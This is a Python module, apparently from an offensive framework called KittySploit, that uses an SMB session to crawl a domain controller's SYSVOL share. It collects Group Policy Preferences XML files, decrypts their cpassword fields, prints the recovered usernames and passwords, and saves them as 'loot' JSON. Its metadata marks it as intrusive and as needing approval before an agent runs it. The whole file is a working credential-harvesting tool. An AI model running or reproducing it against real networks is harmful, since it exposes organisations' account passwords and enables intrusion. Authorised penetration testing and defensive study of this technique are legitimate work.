#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Hunt GPP cpassword files on SYSVOL via an SMB session."""

import json
import os
import tempfile
from typing import List

from kittysploit import *
from lib.protocols.smb.gpp_helpers import GPP_FILENAMES, extract_gpp_secrets
from lib.protocols.smb.smb_session_mixin import SMBSessionMixin


class Module(Post, SMBSessionMixin):
    __info__ = {
        "name": "SMB GPP SYSVOL Hunt",
        "description": (
            "Walk SYSVOL Group Policy XML on a domain controller SMB session "
            "and decrypt legacy cpassword values when present."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.SMB,
        "tags": ["smb", "gpp", "ad", "credentials", "gather", "post"],
        "agent": {
            "risk": "intrusive",
            "approval_required": True,
            "produces": ["credentials", "risk_signals"],
        },
    }

    sysvol_share = OptString("SYSVOL", "Share name hosting SYSVOL", False)
    domain = OptString("", "DNS domain for path (empty = session domain)", False)
    max_files = OptInteger(25, "Max GPP XML files to inspect", False)
    export_json = OptString("", "Loot JSON path", False)

    def _walk_gpp(self, client, share: str, path: str, found: List[str], limit: int) -> None:
        if len(found) >= limit:
            return
        for entry in client.list_path(share, path):
            if len(found) >= limit:
                return
            name = entry.get("name") or ""
            if not name:
                continue
            child = f"{path.rstrip(chr(92))}\\{name}" if path != "\\" else f"\\{name}"
            if entry.get("is_dir"):
                self._walk_gpp(client, share, child, found, limit)
            elif name in GPP_FILENAMES:
                found.append(child)

    def _download_xml(self, client, share: str, remote_path: str) -> str:
        fd, local_path = tempfile.mkstemp(suffix=".xml")
        os.close(fd)
        try:
            if not client.get_file(share, remote_path, local_path):
                return ""
            with open(local_path, "r", encoding="utf-8", errors="replace") as fp:
                return fp.read()
        finally:
            try:
                os.remove(local_path)
            except Exception:
                pass

    def run(self):
        client = self.open_smb()
        info = self.get_smb_connection_info()
        share = str(self.sysvol_share or "SYSVOL").strip()
        domain = str(self.domain or info.get("domain") or "").strip().lower()
        if not domain:
            print_error("domain is required (set option or use a session with domain)")
            return False

        root = f"\\{domain}"
        limit = max(1, int(self.max_files or 25))
        if not client.can_list_path(share, root):
            print_error(f"Cannot list {share}:{root}")
            return False

        paths: List[str] = []
        self._walk_gpp(client, share, root, paths, limit)
        print_info("=" * 80)
        print_status(f"GPP XML candidates: {len(paths)}")

        all_secrets = []
        for remote in paths:
            xml_text = self._download_xml(client, share, remote)
            if not xml_text:
                continue
            secrets = extract_gpp_secrets(xml_text)
            if not secrets:
                continue
            print_warning(f"  {remote} -> {len(secrets)} secret(s)")
            for item in secrets:
                print_info(f"      {item.get('tag')}: user={item.get('username')} pass={item.get('password')}")
                item["remote_path"] = remote
                all_secrets.append(item)

        if self.export_json and all_secrets:
            relpath = str(self.export_json).lstrip("/")
            if hasattr(self, "write_out_dir"):
                self.write_out_dir(relpath, json.dumps(all_secrets, indent=2), quiet=True)
                print_success(f"Loot -> {self.output_dir_path(relpath)}")

        print_success(f"GPP hunt complete ({len(all_secrets)} credential(s))")
        return True